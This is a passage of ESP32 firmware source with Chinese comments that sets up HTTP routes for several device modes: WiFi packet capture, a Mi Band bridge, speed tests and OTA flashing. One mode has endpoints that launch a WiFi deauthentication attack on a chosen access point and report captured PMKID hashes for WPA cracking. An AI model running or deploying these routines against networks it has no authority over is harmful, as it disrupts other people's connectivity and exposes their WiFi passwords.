        gCaptureTimeoutSec = 0xFFFFFFFF;  // 永不停止
      } else {
        gCaptureTimeoutSec = (uint32_t)timeoutVal;
      }
    }
    
    // 解析BSSID
    uint8_t bssid[6];
    if (sscanf(bssidStr.c_str(), "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
               &bssid[0],&bssid[1],&bssid[2],&bssid[3],&bssid[4],&bssid[5]) != 6) {
      jsonError(400,"invalid_bssid",bssidStr.c_str()); return;
    }
    
    startCapture(ssid, bssid, channel, password);
    
    JsonDocument d;
    d["ok"] = true;
    d["ssid"] = ssid;
    d["channel"] = channel;
    d["timeout"] = gCaptureTimeoutSec;
    sendJson(200, d);
  });

  server.on("/p3/connect", HTTP_GET, [](){
    if (!gProject3Mode) { jsonError(403,"not_in_project3",""); return; }
    if (gCaptureRunning) { jsonError(409,"capture_running",""); return; }
    if (!server.hasArg("ssid")) {
      jsonError(400,"missing_params","ssid required"); return;
    }
    String ssid = server.arg("ssid");
    String password = server.hasArg("password") ? server.arg("password") : "";
    int channel = server.hasArg("channel") ? server.arg("channel").toInt() : 0;
    
    // 先断开
    WiFi.disconnect(false, true);
    delay(200);
    WiFi.mode(WIFI_AP_STA);
    delay(50);
    
    gConnectInProgress = true;
    gConnectError = "";
    gWifiConnected = false;
    gConnectedSsid = ssid;
    gConnectStartMs = millis();
    
    if (channel > 0) {
      uint8_t bssid[6] = {0};
      if (server.hasArg("bssid")) {
        sscanf(server.arg("bssid").c_str(), "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
               &bssid[0],&bssid[1],&bssid[2],&bssid[3],&bssid[4],&bssid[5]);
      }
      WiFi.begin(ssid.c_str(), password.c_str(), channel, bssid, false);
    } else {
      WiFi.begin(ssid.c_str(), password.c_str());
    }
    
    Serial.printf("WIFI_CONNECT ssid=%s ch=%d\n", ssid.c_str(), channel);
    
    JsonDocument d;
    d["ok"] = true;
    d["ssid"] = ssid;
    d["connecting"] = true;
    sendJson(200, d);
  });

  server.on("/p3/wifi_status", HTTP_GET, [](){
    if (!gProject3Mode) { jsonError(403,"not_in_project3",""); return; }
    JsonDocument d;
    d["connected"] = gWifiConnected;
    d["connecting"] = gConnectInProgress;
    d["ssid"] = gConnectedSsid;
    d["error"] = gConnectError;
    d["ip"] = WiFi.localIP().toString();
    sendJson(200, d);
  });

  server.on("/p3/deauth_start", HTTP_GET, [](){
    if (!gProject3Mode) { jsonError(403,"not_in_project3",""); return; }
    if (!server.hasArg("bssid") || !server.hasArg("channel")) {
      jsonError(400,"missing_params","bssid, channel required"); return;
    }
    String bssidStr = server.arg("bssid");
    int channel = server.arg("channel").toInt();
    uint8_t bssid[6];
    if (sscanf(bssidStr.c_str(), "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
               &bssid[0],&bssid[1],&bssid[2],&bssid[3],&bssid[4],&bssid[5]) != 6) {
      jsonError(400,"invalid_bssid",bssidStr.c_str()); return;
    }
    startDeauth(bssid, channel);
    JsonDocument d;
    d["ok"] = true;
    d["deauthRunning"] = true;
    sendJson(200, d);
  });

  server.on("/p3/deauth_stop", HTTP_GET, [](){
    if (!gProject3Mode) { jsonError(403,"not_in_project3",""); return; }
    stopDeauth();
    JsonDocument d;
    d["ok"] = true;
    d["deauthSent"] = gDeauthSentCount;
    sendJson(200, d);
  });

  server.on("/p3/stop", HTTP_GET, [](){
    if (!gProject3Mode) { jsonError(403,"not_in_project3",""); return; }
    stopCapture();
    JsonDocument d;
    d["ok"] = true;
    d["frames"] = gCaptureFrameCount;
    d["pcapSize"] = (uint32_t)gPcapSize;
    sendJson(200, d);
  });

  server.on("/p3/status", HTTP_GET, [](){
    if (!gProject3Mode) { jsonError(403,"not_in_project3",""); return; }
    JsonDocument d;
    d["running"] = gCaptureRunning;
    d["finished"] = gCaptureFinished;
    d["frames"] = gCaptureFrameCount;
    d["pcapSize"] = (uint32_t)gPcapSize;
    d["timeout"] = gCaptureTimeoutSec;
    d["startMs"] = gCaptureStartMs;
    d["targetSsid"] = gTargetSsid;
    d["wifiConnected"] = gWifiConnected;
    d["wifiConnecting"] = gConnectInProgress;
    d["wifiError"] = gConnectError;
    d["deauthRunning"] = gDeauthRunning;
    d["deauthSent"] = gDeauthSentCount;
    d["pmkidFound"] = gPmkidFound;
    if (gPmkidFound) {
      char pmkidHex[33];
      for (int i = 0; i < 16; i++) sprintf(pmkidHex + i*2, "%02x", gPmkidData[i]);
      pmkidHex[32] = '\0';
      d["pmkid"] = String(pmkidHex);
      d["pmkidAp"] = macToStr(gPmkidApMac);
      d["pmkidSta"] = macToStr(gPmkidStaMac);
    }
    // 返回日志数组
    JsonArray logs = d["logs"].to<JsonArray>();
    for (int i = 0; i < gCaptureLogCount; i++) {
      int idx = (gCaptureLogHead + i) % CAPTURE_LOG_MAX;
      logs.add(gCaptureLog[idx]);
    }
    sendJson(200, d);
  });

  server.on("/p3/download", HTTP_GET, [](){
    if (!gProject3Mode) { jsonError(403,"not_in_project3",""); return; }
    if (gPcapSize == 0 || !gPcapBuffer) {
      jsonError(404,"no_data","No capture data available"); return;
    }
    // 分块发送二进制PCAP文件
    server.sendHeader("Content-Disposition", "attachment; filename=\"capture.pcap\"");
    server.setContentLength(gPcapSize);
    server.send(200, "application/octet-stream", "");
    // 分块写入
    size_t offset = 0;
    const size_t chunkSize = 1400;
    while (offset < gPcapSize) {
      size_t remaining = gPcapSize - offset;
      size_t toSend = (remaining < chunkSize) ? remaining : chunkSize;
      server.sendContent((const char*)(gPcapBuffer + offset), toSend);
      offset += toSend;
    }
  });

  server.on("/p3/packets", HTTP_GET, [](){
    if (!gProject3Mode) { jsonError(403,"not_in_project3",""); return; }
    JsonDocument d;
    d["total"] = gPacketTotalCount;
    d["count"] = gPacketLogCount;
    JsonArray packets = d["packets"].to<JsonArray>();
    for (int i = 0; i < gPacketLogCount; i++) {
      int idx = (gPacketLogHead + i) % PACKET_LOG_MAX;
      JsonObject p = packets.add<JsonObject>();
      p["no"] = gPacketTotalCount - gPacketLogCount + i + 1;
      p["ts"] = gPacketLog[idx].timestamp;
      p["type"] = gPacketLog[idx].frameType;
      p["subtype"] = gPacketLog[idx].subtype;
      p["src"] = macToStr(gPacketLog[idx].srcMac);
      p["dst"] = macToStr(gPacketLog[idx].dstMac);
      p["bssid"] = macToStr(gPacketLog[idx].bssidMac);
      p["rssi"] = gPacketLog[idx].rssi;
      p["ch"] = gPacketLog[idx].channel;
      p["len"] = gPacketLog[idx].length;
      p["protocol"] = gPacketLog[idx].protocol;
      p["info"] = gPacketLog[idx].info;
    }
    sendJson(200, d);
  });

  // ====== 项目4：小米手环上网桥接路由 ======
  server.on("/p4/wifi/scan", HTTP_GET, [](){
    if (!gProject4Mode) { jsonError(403,"not_in_project4",""); return; }
    const bool start = server.arg("start") == "1";
    const int state = WiFi.scanComplete();
    JsonDocument response;
    response["ok"] = true;
    if (start) {
      if (state == WIFI_SCAN_RUNNING) {
        response["scanning"] = true;
        sendJson(202, response);
        return;
      }
      if (state >= 0) WiFi.scanDelete();
      // 和项目3完全相同：确保是AP+STA模式再扫描
      WiFi.mode(WIFI_AP_STA);
      const int started = WiFi.scanNetworks(true, true);
      if (started == WIFI_SCAN_FAILED) {
        jsonError(503, "wifi_scan_failed", "unable to start scan");
        return;
      }
      response["scanning"] = true;
      sendJson(202, response);
      return;
    }
    if (state == WIFI_SCAN_RUNNING) {
      response["scanning"] = true;
      sendJson(200, response);
      return;
    }
    if (state < 0) {
      response["ready"] = false;
      sendJson(200, response);
      return;
    }
    JsonArray networks = response["networks"].to<JsonArray>();
    for (int i = 0; i < state; i++) {
      JsonObject net = networks.add<JsonObject>();
      net["ssid"] = WiFi.SSID(i);
      net["bssid"] = WiFi.BSSIDstr(i);
      net["rssi"] = WiFi.RSSI(i);
      net["channel"] = WiFi.channel(i);
      net["secure"] = WiFi.encryptionType(i) != WIFI_AUTH_OPEN;
      net["encryption"] = (int)WiFi.encryptionType(i);
    }
    WiFi.scanDelete();
    response["ready"] = true;
    sendJson(200, response);
  });

  server.on("/p4/wifi/connect", HTTP_GET, [](){
    if (!gProject4Mode) { jsonError(403,"not_in_project4",""); return; }
    if (!server.hasArg("ssid")) { jsonError(400,"missing_params","ssid required"); return; }
    String ssid = server.arg("ssid");
    String password = server.hasArg("password") ? server.arg("password") : "";
    // 和项目一一样：直接 begin，不调 disconnect（WiFi.begin 内部会处理断开重连）
    // WiFi.setAutoReconnect(true) 已在 setup 中设置
    gP4WifiConnecting = true;
    gP4WifiConnected = false;
    gP4WifiError = "";
    gP4WifiSsid = ssid;
    gP4WifiConnectStartMs = millis();
    WiFi.begin(ssid.c_str(), password.c_str());
    Serial.printf("P4_WIFI_CONNECT ssid=%s\n", ssid.c_str());
    JsonDocument d;
    d["ok"] = true;
    d["ssid"] = ssid;
    d["connecting"] = true;
    sendJson(200, d);
  });

  server.on("/p4/wifi/confirm", HTTP_POST, [](){
    if (!gProject4Mode) { jsonError(403,"not_in_project4",""); return; }
    // 保存 WiFi 凭据到 NVS（不重启）
    String b = body();
    JsonDocument d;
    if (!b.isEmpty() && !deserializeJson(d, b)) {
      String ssid = d["ssid"] | "";
      String pass = d["password"] | "";
      String btKey = d["btKey"] | "";
      if (!ssid.isEmpty()) {
        prefs.putString("ssid", ssid);
        prefs.putString("wifi_pass", pass);
        gP4WifiSsid = ssid;
      }
      if (!btKey.isEmpty()) {
        prefs.putString("p4_bt_key", btKey);
        gP4BtKey = btKey;
      }
    } else {
      // 也支持 query 参数
      if (server.hasArg("ssid")) {
        String ssid = server.arg("ssid");
        String pass = server.hasArg("password") ? server.arg("password") : "";
        prefs.putString("ssid", ssid);
        prefs.putString("wifi_pass", pass);
        gP4WifiSsid = ssid;
      }
    }
    JsonDocument resp;
    resp["ok"] = true;
    resp["configWritten"] = true;
    resp["wifiSaved"] = (WiFi.status() == WL_CONNECTED);
    resp["keySaved"] = !gP4BtKey.isEmpty();
    resp["wifiConnected"] = (WiFi.status() == WL_CONNECTED);
    resp["btConnected"] = gP4SppConnected;
    resp["rebooting"] = false;
    sendJson(200, resp);
  });

  server.on("/p4/wifi/status", HTTP_GET, [](){
    if (!gProject4Mode) { jsonError(403,"not_in_project4",""); return; }
    JsonDocument d;
    d["connected"] = (WiFi.status() == WL_CONNECTED);
    d["connecting"] = gP4WifiConnecting;
    d["ssid"] = gP4WifiSsid;
    d["ip"] = WiFi.localIP().toString();
    d["error"] = gP4WifiError;
    sendJson(200, d);
  });

  server.on("/p4/bt/scan", HTTP_GET, [](){
    if (!gProject4Mode) { jsonError(403,"not_in_project4",""); return; }
    JsonDocument response;
    response["ok"] = true;
    if (server.arg("start") == "1") {
      if (!gP4BtScanRunning && !p4StartBluetoothScan()) {
        jsonError(503, "bluetooth_scan_unavailable", "p4 scan cannot start");
        return;
      }
      response["scanning"] = true;
      sendJson(202, response);
      return;
    }
    if (gP4BtScanRunning) {
      response["scanning"] = true;
      sendJson(200, response);
      return;
    }
    if (!gP4BtScanReady) {
      response["ready"] = false;
      sendJson(200, response);
      return;
    }
    if (gP4BtScanFailed) {
      jsonError(503, "bluetooth_scan_failed", "P4 BT discovery failed");
      return;
    }
    JsonArray devices = response["devices"].to<JsonArray>();
    const uint8_t count = gP4BtResultCount;
    for (uint8_t i = 0; i < count; ++i) {
      const SetupBluetoothDevice& device = gP4BtResults[i];
      if (device.address[0] == '\0') continue;
      JsonObject item = devices.add<JsonObject>();
      item["name"] = device.name;
      item["address"] = device.address;
      item["rssi"] = device.rssi;
      item["cod"] = device.cod;
    }
    response["ready"] = true;
    sendJson(200, response);
  });

  server.on("/p4/bt/connect", HTTP_GET, [](){
    if (!gProject4Mode) { jsonError(403,"not_in_project4",""); return; }
    if (!server.hasArg("address")) { jsonError(400,"missing_params","address required"); return; }
    String addr = server.arg("address");
    addr.toUpperCase();
    String name = server.hasArg("name") ? server.arg("name") : addr;
    String key = server.hasArg("key") ? server.arg("key") : "";

    // 停止代理
    p4StopProxy();

    // 使用 Classic BT SPP 连接设备（和项目一相同，会触发配对请求）
    bool connected = p4ConnectSpp(addr);
    if (connected) {
      gP4BtConnected = true;
      gP4BtConnecting = false;
      gP4BtAddr = addr;
      gP4BtName = name;
      gP4BtKey = key;
      // 保存到 NVS
      prefs.putString("p4_bt_addr", addr);
      prefs.putString("p4_bt_name", name);
      prefs.putString("p4_bt_key", key);
      Serial.printf("P4_SPP_SAVED addr=%s name=%s key=%s\n", addr.c_str(), name.c_str(), key.length() > 0 ? "set" : "empty");
      JsonDocument d;
      d["ok"] = true;
      d["connected"] = true;
      d["address"] = addr;
      d["name"] = name;
      d["keySet"] = !key.isEmpty();
      d["sppChannel"] = gWatchResolvedSppChannel;
      sendJson(200, d);
    } else {
      gP4BtConnected = false;
      gP4BtConnecting = false;
      Serial.printf("P4_SPP_CONNECT_FAILED addr=%s\n", addr.c_str());
      jsonError(503, "spp_connect_failed", "cannot connect via SPP. Check MAC address and ensure device is in pairing range.");
    }
  });

  server.on("/p4/bt/disconnect", HTTP_GET, [](){
    if (!gProject4Mode) { jsonError(403,"not_in_project4",""); return; }
    p4StopProxy();
    if (gP4SppConnected) {
      watchBt.disconnect();
      watchBt.end();
      gP4SppConnected = false;
      gP4BtConnected = false;
    }
    JsonDocument d;
    d["ok"] = true;
    d["connected"] = false;
    sendJson(200, d);
  });

  server.on("/p4/proxy/start", HTTP_POST, [](){
    if (!gProject4Mode) { jsonError(403,"not_in_project4",""); return; }
    if (!gP4SppConnected) { jsonError(409,"bt_not_connected","connect Mi Band first"); return; }
    String b = body();
    JsonDocument d;
    if (!b.isEmpty() && !deserializeJson(d, b)) {
      String pkg = d["package"] | "";
      if (!pkg.isEmpty()) gP4ActivePackage = pkg;
    } else if (server.hasArg("package")) {
      gP4ActivePackage = server.arg("package");
    }
    if (gP4ActivePackage.isEmpty()) {
      jsonError(400,"missing_package","quick app package name required");
      return;
    }
    p4StartProxy();
    prefs.putString("p4_package", gP4ActivePackage);
    JsonDocument resp;
    resp["ok"] = true;
    resp["proxyRunning"] = true;
    resp["package"] = gP4ActivePackage;
    sendJson(200, resp);
  });

  server.on("/p4/proxy/stop", HTTP_POST, [](){
    if (!gProject4Mode) { jsonError(403,"not_in_project4",""); return; }
    p4StopProxy();
    JsonDocument resp;
    resp["ok"] = true;
    resp["proxyRunning"] = false;
    resp["fetchCount"] = gP4FetchCount;
    resp["fetchErrors"] = gP4FetchErrors;
    sendJson(200, resp);
  });

  server.on("/p4/status", HTTP_GET, [](){
    if (!gProject4Mode) { jsonError(403,"not_in_project4",""); return; }
    JsonDocument d;
    d["wifiConnected"] = (WiFi.status() == WL_CONNECTED);
    d["wifiConnecting"] = gP4WifiConnecting;
    d["wifiSsid"] = gP4WifiSsid;
    d["wifiIp"] = WiFi.localIP().toString();
    d["wifiError"] = gP4WifiError;
    d["btConnected"] = gP4SppConnected;
    d["btConnecting"] = gP4BtConnecting;
    d["btAddr"] = gP4BtAddr;
    d["btName"] = gP4BtName;
    d["btKeySet"] = !gP4BtKey.isEmpty();
    d["btScanning"] = gP4BtScanRunning;
    d["sppChannel"] = gWatchResolvedSppChannel;
    d["proxyRunning"] = gP4ProxyRunning;
    d["activePackage"] = gP4ActivePackage;
    d["peerPackage"] = gP4PeerPackage;
    d["hsDone"] = gP4HsDone;
    d["fetchCount"] = gP4FetchCount;
    d["fetchErrors"] = gP4FetchErrors;
    d["lastFetchUrl"] = gP4LastFetchUrl;
    d["lastFetchStatus"] = gP4LastFetchStatus;
    sendJson(200, d);
  });

  // 配网模式下作为 captive portal：把手机连上热点后自动弹出的探测请求
  // 全部重定向到配置页，让手机浏览器自动打开配置界面。
  server.onNotFound([](){
    if (gSetupMode || gProject2Mode || gProject3Mode || gProject4Mode || gProject5Mode || gOtaMode) {
      server.sendHeader("Location", "/", true);
      server.send(302, "text/plain", "redirect to main");
      return;
    }
    jsonError(404,"not_found",server.uri());
  });

  // ====== 项目5：网络测速路由 ======
  server.on("/p5/wifi/scan", HTTP_GET, [](){
    if (!gProject5Mode) { jsonError(403,"not_in_project5",""); return; }
    const bool start = server.arg("start") == "1";
    const int state = WiFi.scanComplete();
    JsonDocument response;
    response["ok"] = true;
    if (start) {
      if (state == WIFI_SCAN_RUNNING) { response["scanning"] = true; sendJson(202, response); return; }
      if (state >= 0) WiFi.scanDelete();
      WiFi.mode(WIFI_AP_STA);
      const int started = WiFi.scanNetworks(true, true);
      if (started == WIFI_SCAN_FAILED) { jsonError(503, "wifi_scan_failed", "unable to start scan"); return; }
      response["scanning"] = true;
      sendJson(202, response);
      return;
    }
    if (state == WIFI_SCAN_RUNNING) { response["scanning"] = true; sendJson(200, response); return; }
    if (state < 0) { response["ready"] = false; sendJson(200, response); return; }
    JsonArray networks = response["networks"].to<JsonArray>();
    for (int i = 0; i < state; i++) {
      JsonObject net = networks.add<JsonObject>();
      net["ssid"] = WiFi.SSID(i);
      net["rssi"] = WiFi.RSSI(i);
      net["secure"] = WiFi.encryptionType(i) != WIFI_AUTH_OPEN;
    }
    WiFi.scanDelete();
    response["ready"] = true;
    sendJson(200, response);
  });

  server.on("/p5/wifi/connect", HTTP_POST, [](){
    if (!gProject5Mode) { jsonError(403,"not_in_project5",""); return; }
    if (!server.hasArg("ssid")) { jsonError(400,"missing_params","ssid required"); return; }
    String ssid = server.arg("ssid");
    String password = server.hasArg("password") ? server.arg("password") : "";
    WiFi.begin(ssid.c_str(), password.c_str());
    Serial.printf("P5_WIFI_CONNECT ssid=%s\n", ssid.c_str());
    JsonDocument d;
    d["ok"] = true;
    d["connecting"] = true;
    sendJson(200, d);
  });

  server.on("/p5/wifi/status", HTTP_GET, [](){
    if (!gProject5Mode) { jsonError(403,"not_in_project5",""); return; }
    JsonDocument d;
    d["ok"] = true;
    d["connected"] = (WiFi.status() == WL_CONNECTED);
    d["ssid"] = WiFi.SSID();
    d["ip"] = WiFi.localIP().toString();
    d["rssi"] = WiFi.RSSI();
    sendJson(200, d);
  });

  server.on("/p5/wifi/save", HTTP_POST, [](){
    if (!gProject5Mode) { jsonError(403,"not_in_project5",""); return; }
    String ssid = server.arg("ssid");
    String pass = server.arg("password");
    if (!ssid.isEmpty()) {
      prefs.putString("p5_ssid", ssid);
      prefs.putString("p5_pass", pass);
    }
    JsonDocument d;
    d["ok"] = true;
    d["saved"] = !ssid.isEmpty();
    sendJson(200, d);
  });

  // 测速：启动下行测速（后台任务）
  server.on("/p5/speedtest/download", HTTP_GET, [](){
    if (!gProject5Mode) { jsonError(403,"not_in_project5",""); return; }
    if (WiFi.status() != WL_CONNECTED) { jsonError(503,"wifi_not_connected",""); return; }
    if (gSpeedTestRunning) { jsonError(409,"already_running","测速正在进行中"); return; }
    gSpeedTestHost = server.hasArg("host") ? server.arg("host") : "bing.com";
    int durationSec = server.hasArg("duration") ? server.arg("duration").toInt() : 20;
    if (durationSec < 0) durationSec = 20;
    gSpeedTestDurationMs = (durationSec == 0) ? 0xFFFFFFFF : (unsigned long)durationSec * 1000;
    xTaskCreatePinnedToCore(speedTestTask, "speedtest_dl", 8192, (void*)(intptr_t)true, 1, nullptr, 1);
    JsonDocument d;
    d["ok"] = true;
    d["msg"] = "download test started";
    d["host"] = gSpeedTestHost;
    d["duration"] = durationSec;
    sendJson(200, d);
    Serial.printf("P5_DOWNLOAD_START host=%s duration=%d\n", gSpeedTestHost.c_str(), durationSec);
  });

  // 测速：启动上行测速（后台任务）
  server.on("/p5/speedtest/upload", HTTP_GET, [](){
    if (!gProject5Mode) { jsonError(403,"not_in_project5",""); return; }
    if (WiFi.status() != WL_CONNECTED) { jsonError(503,"wifi_not_connected",""); return; }
    if (gSpeedTestRunning) { jsonError(409,"already_running","测速正在进行中"); return; }
    gSpeedTestHost = server.hasArg("host") ? server.arg("host") : "bing.com";
    int durationSec = server.hasArg("duration") ? server.arg("duration").toInt() : 20;
    if (durationSec < 0) durationSec = 20;
    gSpeedTestDurationMs = (durationSec == 0) ? 0xFFFFFFFF : (unsigned long)durationSec * 1000;
    xTaskCreatePinnedToCore(speedTestTask, "speedtest_ul", 8192, (void*)(intptr_t)false, 1, nullptr, 1);
    JsonDocument d;
    d["ok"] = true;
    d["msg"] = "upload test started";
    d["host"] = gSpeedTestHost;
    d["duration"] = durationSec;
    sendJson(200, d);
    Serial.printf("P5_UPLOAD_START host=%s duration=%d\n", gSpeedTestHost.c_str(), durationSec);
  });

  // 测速：实时状态轮询
  server.on("/p5/speedtest/status", HTTP_GET, [](){
    if (!gProject5Mode) { jsonError(403,"not_in_project5",""); return; }
    JsonDocument d;
    d["ok"] = true;
    d["running"] = gSpeedTestRunning;
    d["completed"] = gSpeedTestCompleted;
    d["stopped"] = (bool)gSpeedTestStop;
    d["mode"] = gSpeedTestDownloadMode ? "download" : "upload";
    d["totalBytes"] = (uint64_t)gSpeedTestTotalBytes;
    unsigned long elapsed = gSpeedTestRunning ? (millis() - gSpeedTestStartMs) : 0;
    if (gSpeedTestCompleted) {
      elapsed = gSpeedTestLastUpdateMs > 0 ? (gSpeedTestLastUpdateMs - gSpeedTestStartMs) : 0;
    }
    d["elapsedMs"] = elapsed > 0 ? elapsed : 1;
    d["kbps"] = gSpeedTestCurrentKbps;
    d["mbps"] = gSpeedTestCurrentKbps / 1024.0;
    d["maxKbps"] = gSpeedTestMaxKbps;
    d["host"] = gSpeedTestHost;
    sendJson(200, d);
  });

  // 测速：停止
  server.on("/p5/speedtest/stop", HTTP_POST, [](){
    if (!gProject5Mode) { jsonError(403,"not_in_project5",""); return; }
    gSpeedTestStop = true;
    JsonDocument d;
    d["ok"] = true;
    d["msg"] = "stop requested";
    sendJson(200, d);
    Serial.println("P5_SPEEDTEST_STOP requested");
  });

  // Ping / 连通性测试
  server.on("/p5/ping", HTTP_GET, [](){
    if (!gProject5Mode) { jsonError(403,"not_in_project5",""); return; }
    if (WiFi.status() != WL_CONNECTED) { jsonError(503,"wifi_not_connected",""); return; }
    String host = server.hasArg("host") ? server.arg("host") : "baidu.com";
    int count = server.hasArg("count") ? server.arg("count").toInt() : 5;
    if (count < 1) count = 5;
    if (count > 50) count = 50;

    JsonDocument d;
    d["ok"] = true;
    d["host"] = host;

    // DNS解析
    IPAddress resolvedIp;
    bool dnsOk = WiFi.hostByName(host.c_str(), resolvedIp);
    if (!dnsOk) {
      d["resolved"] = false;
      d["error"] = "dns_failed";
      sendJson(200, d);
      return;
    }
    d["resolved"] = true;
    d["ip"] = resolvedIp.toString();

    JsonArray pings = d["pings"].to<JsonArray>();
    int sentCount = 0, recvCount = 0;
    unsigned long totalRtt = 0;
    unsigned long minRtt = 99999, maxRtt = 0;

    for (int i = 0; i < count; ++i) {
      sentCount++;
      unsigned long startMs = millis();
      WiFiClient client;
      client.setTimeout(3000);
      bool connected = client.connect(resolvedIp, 80);
      unsigned long rtt = millis() - startMs;

      JsonObject p = pings.add<JsonObject>();
      if (connected) {
        p["seq"] = i + 1;
        p["rtt"] = rtt;
        p["ok"] = true;
        recvCount++;
        totalRtt += rtt;
        if (rtt < minRtt) minRtt = rtt;
        if (rtt > maxRtt) maxRtt = rtt;
        client.stop();
      } else {
        p["seq"] = i + 1;
        p["ok"] = false;
        p["error"] = "timeout";
      }
      delay(100); // 间隔100ms
    }

    d["sent"] = sentCount;
    d["received"] = recvCount;
    d["loss"] = (int)((1.0 - (double)recvCount / sentCount) * 100);
    if (recvCount > 0) {
      d["minRtt"] = minRtt;
      d["maxRtt"] = maxRtt;
      d["avgRtt"] = totalRtt / recvCount;
    }
    sendJson(200, d);
    Serial.printf("P5_PING host=%s ip=%s sent=%d recv=%d loss=%d%%\n", host.c_str(), resolvedIp.toString().c_str(), sentCount, recvCount, (int)((1.0 - (double)recvCount / sentCount) * 100));
  });

  // ====== OTA 空中升级路由 ======
  // 上传固件文件并写入Flash
  // firmware.bin → 使用Update库写入OTA分区（支持自动回滚）
  // bootloader.bin/partitions.bin/自定义 → 原始SPI Flash写入
  server.on("/ota/upload", HTTP_POST, [](){
    // 响应处理：上传完成后调用
    if (!gOtaMode) { jsonError(403,"not_in_ota_mode",""); return; }

    JsonDocument d;
    if (!s_otaError.isEmpty()) {
      d["ok"] = false;
      d["error"] = s_otaError;
      d["file"] = s_otaFileName;
      d["written"] = (uint32_t)s_otaTotalWritten;
      sendJson(500, d);
      digitalWrite(kHeartbeatLedPin, LOW);
      Serial.printf("OTA_UPLOAD_ERROR: %s\n", s_otaError.c_str());
      return;
    }

    // 如果是固件OTA更新，需要finalize
    if (s_otaIsFirmware) {
      if (!Update.end(true)) {
        d["ok"] = false;
        d["error"] = String("固件写入失败: ") + Update.errorString();
        d["file"] = s_otaFileName;
        sendJson(500, d);
        digitalWrite(kHeartbeatLedPin, LOW);
        Serial.printf("OTA_UPDATE_END_FAILED: %s\n", Update.errorString());
        return;
      }
      Serial.println("OTA_UPDATE_END_SUCCESS firmware written to OTA partition");
    }

    d["ok"] = true;
    d["file"] = s_otaFileName;
    d["addr"] = s_otaFlashAddr;
    d["size"] = (uint32_t)s_otaTotalWritten;
    d["firmware"] = s_otaIsFirmware;
    d["msg"] = s_otaIsFirmware ? "固件写入完成(支持回滚保护)，LED常亮2秒后重启" : "写入完成，LED常亮2秒后重启";
    sendJson(200, d);

    Serial.printf("OTA_UPLOAD_SUCCESS file=%s addr=0x%08X size=%u firmware=%d\n",
                  s_otaFileName.c_str(), s_otaFlashAddr, s_otaTotalWritten, s_otaIsFirmware);

    // LED常亮2秒，然后灭掉重启
    digitalWrite(kHeartbeatLedPin, HIGH);
    delay(2000);
    digitalWrite(kHeartbeatLedPin, LOW);
    delay(100);
    Serial.println("OTA_REBOOTING...");
    ESP.restart();
  }, [](){
    // 上传处理回调
    HTTPUpload& upload = server.upload();

    if (upload.status == UPLOAD_FILE_START) {
      s_otaFileName = upload.filename;
      String addrStr = server.arg("addr");
      s_otaFlashAddr = addrStr.isEmpty() ? 0x10000 : strtoul(addrStr.c_str(), nullptr, 0);
      s_otaWriteAddr = s_otaFlashAddr;
      s_otaTotalWritten = 0;
      s_otaError = "";
      s_otaLastErasedSector = 0xFFFFFFFF;

      // 判断是否为固件文件（firmware.bin 或地址0x10000）
      String fnameLower = s_otaFileName;
      fnameLower.toLowerCase();
      s_otaIsFirmware = (fnameLower.indexOf("firmware") >= 0 || s_otaFlashAddr == 0x10000);

      Serial.printf("OTA_UPLOAD_START file=%s addr=0x%08X firmware=%d\n",
                    s_otaFileName.c_str(), s_otaFlashAddr, s_otaIsFirmware);
      digitalWrite(kHeartbeatLedPin, LOW);

      if (s_otaIsFirmware) {
        // 使用Update库：自动写入下一个OTA分区，支持回滚
        uint32_t updateSize = upload.totalSize > 0 ? upload.totalSize : UPDATE_SIZE_UNKNOWN;
        if (!Update.begin(updateSize, U_FLASH)) {
          s_otaError = "Update.begin失败: " + String(Update.errorString());
          Serial.printf("OTA_UPDATE_BEGIN_FAILED: %s\n", Update.errorString());
        } else {
          Serial.println("OTA_UPDATE_BEGIN ok, writing to next OTA partition");
        }
      }

    } else if (upload.status == UPLOAD_FILE_WRITE) {
      if (!s_otaError.isEmpty()) return;

      // LED闪烁指示升级中
      static unsigned long lastBlink = 0;
      if (millis() - lastBlink > 100) {
        digitalWrite(kHeartbeatLedPin, !digitalRead(kHeartbeatLedPin));
        lastBlink = millis();
      }

      if (s_otaIsFirmware) {
        // 使用Update库写入（自动处理分区、擦除等）
        size_t written = Update.write(upload.buf, upload.currentSize);
        if (written != upload.currentSize) {
          s_otaError = "Update.write失败: " + String(Update.errorString());
          Serial.printf("OTA_UPDATE_WRITE_FAILED: %s (wrote %u/%u)\n", Update.errorString(), written, upload.currentSize);
          return;
        }
      } else {
        // 原始SPI Flash写入（用于bootloader/partitions等）
        uint32_t startSector = s_otaWriteAddr / 0x1000;
        uint32_t endSector = (s_otaWriteAddr + upload.currentSize - 1) / 0x1000;
        for (uint32_t sec = startSector; sec <= endSector; sec++) {
          if (sec != s_otaLastErasedSector) {
            esp_err_t err = spi_flash_erase_sector(sec);
            if (err != ESP_OK) {
              s_otaError = "擦除扇区失败 sec=" + String(sec) + " err=" + String(esp_err_to_name(err));
              return;
            }
            s_otaLastErasedSector = sec;
          }
        }

        size_t writeSize = (upload.currentSize + 3) & ~3;
        uint8_t* writeBuf = (uint8_t*)malloc(writeSize);
        if (!writeBuf) {
          s_otaError = "内存不足，无法分配写入缓冲区";
          return;
        }
        memcpy(writeBuf, upload.buf, upload.currentSize);
        if (writeSize > upload.currentSize) {
          memset(writeBuf + upload.currentSize, 0xFF, writeSize - upload.currentSize);
        }
        esp_err_t err = spi_flash_write(s_otaWriteAddr, (uint32_t*)writeBuf, writeSize);
        free(writeBuf);
        if (err != ESP_OK) {
          s_otaError = "写入Flash失败 addr=0x" + String(s_otaWriteAddr, HEX) + " err=" + String(esp_err_to_name(err));
          return;
        }
        s_otaWriteAddr += upload.currentSize;
      }

      s_otaTotalWritten += upload.currentSize;

      static unsigned long lastProgressPrint = 0;
      if (s_otaTotalWritten - lastProgressPrint >= 4096 || s_otaTotalWritten < 4096) {
        Serial.printf("OTA_UPLOAD_PROGRESS %u bytes\n", s_otaTotalWritten);
        lastProgressPrint = s_otaTotalWritten;
      }

    } else if (upload.status == UPLOAD_FILE_END) {
      Serial.printf("OTA_UPLOAD_END file=%s total=%u firmware=%d\n",
                    s_otaFileName.c_str(), s_otaTotalWritten, s_otaIsFirmware);

    } else if (upload.status == UPLOAD_FILE_ABORTED) {
      s_otaError = "上传被中断";
      if (s_otaIsFirmware) Update.abort();
      Serial.println("OTA_UPLOAD_ABORTED");
    }
  });

  // OTA状态
  server.on("/ota/status", HTTP_GET, [](){
    if (!gOtaMode) { jsonError(403,"not_in_ota_mode",""); return; }
